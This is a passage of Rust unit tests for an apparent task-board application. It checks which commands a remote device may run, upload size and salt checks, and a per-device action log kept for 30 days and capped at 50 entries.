        // you on this host, for the window's Inbox and views for you on another computer (GA-374)
        assert_eq!(call(&h, scope, "you_id", json!({})), Ok(json!(h.st.you_id)), "{scope}");
        let dir = call(&h, scope, "remote_directory", json!({})).unwrap();
        assert_eq!(dir["projects"][0]["id"], p.as_str(), "{scope}: {dir}");
        // a file of more than 100 MB is refused before anything is read; one without a session can't arrive
        let big = call(&h, scope, "remote_take_upload", json!({ "blobId": "0198c0de-0000-7000-8000-000000000001", "name": "big.bin",
            "bytes": 104_857_601u64, "sha256": "a".repeat(64) }));
        assert_eq!(big, refused("Files from another device can be up to 100 MB.", "refused"), "{scope}");
        // GA-380: the blob key's salt (32 bytes, base64) comes with it; without one it is refused
        let gone = call(&h, scope, "remote_take_upload", json!({ "blobId": "0198c0de-0000-7000-8000-000000000001", "name": "a.txt",
            "bytes": 3, "sha256": "a".repeat(64), "salt": "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=" }));
        assert!(matches!(&gone, Err((m, kind)) if kind == "failed" && m.contains("ended before its file arrived")), "{scope}: {gone:?}");
        let no_salt = call(&h, scope, "remote_take_upload", json!({ "blobId": "0198c0de-0000-7000-8000-000000000001", "name": "a.txt",
            "bytes": 3, "sha256": "a".repeat(64) }));
        assert_eq!(no_salt, Err(("The file's salt is missing.".to_string(), "failed".to_string())), "{scope}");
    }
    // `you_id` is a read of the allowlist and not the window's own; the session's own commands are on neither list
    assert!(dispatch::ALLOWED.contains(&"you_id") && !dispatch::HOST_ONLY.contains(&"you_id"));
    assert!(!gizai_lib::remote::forward::window_own("you_id"));
    for cmd in dispatch::SESSION {
        assert!(!dispatch::ALLOWED.contains(cmd) && !dispatch::HOST_ONLY.contains(cmd), "{cmd}");
    }
    // nothing of those is a write the host keeps
    assert!(dispatch::device_log(&h.st, MAC).unwrap().is_empty());
}

// ---- remote_log ----

#[test]
fn a_devices_writes_are_kept_and_listed_newest_first_and_its_reads_refusals_and_failures_are_not() {
    let h = host();
    let id = project(&h);
    let card = call(&h, "full", "create_task", json!({ "input": { "projectId": id, "title": "Export invoices" } })).unwrap();
    let card = card.as_str().unwrap().to_string();
    // the command ran on PC as if clicked there
    let t = gizai_core::tasks::get(&h.st.db, &card).unwrap();
    assert_eq!((t.title.as_str(), t.identifier.as_str()), ("Export invoices", "KADE-1"));
    std::thread::sleep(std::time::Duration::from_millis(5));
    call(&h, "full", "add_comment", json!({ "taskId": card, "bodyMd": "Done on the MacBook" })).unwrap();
    assert_eq!(gizai_core::comments::list(&h.st.db, &card).unwrap().iter().filter(|c| c.body_md == "Done on the MacBook").count(), 1);
    // reads, refusals and failures aren't writes
    call(&h, "full", "list_tasks", json!({ "filter": {} })).unwrap();
    call(&h, "full", "get_task", json!({ "id": card })).unwrap();
    let _ = call(&h, "full", "terminal_open", json!({}));
    let failed = call(&h, "full", "add_comment", json!({ "taskId": "no-such-card", "bodyMd": "x" }));
    assert!(matches!(&failed, Err((_, kind)) if kind == "failed"), "{failed:?}");

    let log = dispatch::device_log(&h.st, MAC).unwrap();
    let rows: Vec<(&str, Option<&str>)> = log.iter().map(|a| (a.cmd.as_str(), a.target.as_deref())).collect();
    assert_eq!(rows, vec![("add_comment", Some("KADE-1")), ("create_task", Some("KADE-1"))], "newest first");
    assert!(log[0].at >= log[1].at && log[0].at > 0);
    // the contract's JSON (src/types.ts: RemoteAction)
    let v = serde_json::to_value(&log[0]).unwrap();
    assert_eq!(v.as_object().unwrap().keys().cloned().collect::<BTreeSet<_>>(), ["at", "cmd", "target"].map(String::from).into());
    // another device's are its own; the id is read as the relay writes it (any case)
    assert!(dispatch::device_log(&h.st, "another-device").unwrap().is_empty());
    assert_eq!(dispatch::device_log(&h.st, &MAC.to_uppercase()).unwrap().len(), 2);
}

#[test]
fn remote_log_keeps_a_devices_writes_30_days_and_lists_its_last_50() {
    let h = host();
    let now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_millis() as i64;
    let day = 24 * 60 * 60 * 1000;
    h.st.db.write(None, |w| {
        let c = w.conn();
        c.execute("INSERT INTO remote_log(device_id, at, cmd, target) VALUES (?1, ?2, 'add_comment', 'KADE-9')", rusqlite::params![MAC, now - 31 * day])?;
        c.execute("INSERT INTO remote_log(device_id, at, cmd, target) VALUES (?1, ?2, 'move_task', 'KADE-8')", rusqlite::params![MAC, now - 29 * day])?;
        Ok(())
    }).unwrap();
    let log = dispatch::device_log(&h.st, MAC).unwrap();
    assert_eq!(log.iter().map(|a| a.cmd.as_str()).collect::<Vec<_>>(), vec!["move_task"], "31 days ago is no longer shown");
    assert_eq!(dispatch::LOG_DAYS, 30);

    // the next write removes what is older than 30 days
    for i in 0..55 {
        call(&h, "full", "save_label", json!({ "id": null, "name": format!("label {i}"), "color": null })).unwrap();
    }
    let left: i64 = h.st.db.read(|c| Ok(c.query_row("SELECT count(*) FROM remote_log WHERE at < ?1", [now - 30 * day], |r| r.get(0))?)).unwrap();
    assert_eq!(left, 0, "writes older than 30 days are removed");
    let log = dispatch::device_log(&h.st, MAC).unwrap();
    assert_eq!(log.len(), 50, "the last 50");
    assert!(log.iter().all(|a| a.cmd == "save_label"), "newest first: the 29-day-old one is past the 50");
    assert!(log.windows(2).all(|w| w[0].at >= w[1].at));
}
